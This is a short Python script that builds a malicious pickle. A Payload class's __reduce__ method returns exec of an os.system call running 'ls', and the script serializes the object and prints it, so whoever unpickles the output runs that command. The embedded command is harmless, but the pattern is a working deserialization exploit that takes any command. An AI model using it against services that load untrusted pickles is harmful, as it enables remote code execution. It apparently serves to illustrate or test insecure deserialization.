import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    serialized = pickle.dumps(payload)
    return serialized


def main():
    payload = Payload()
    serialized = makePickleData(payload)
    print(serialized)


if __name__ == "__main__":
    main()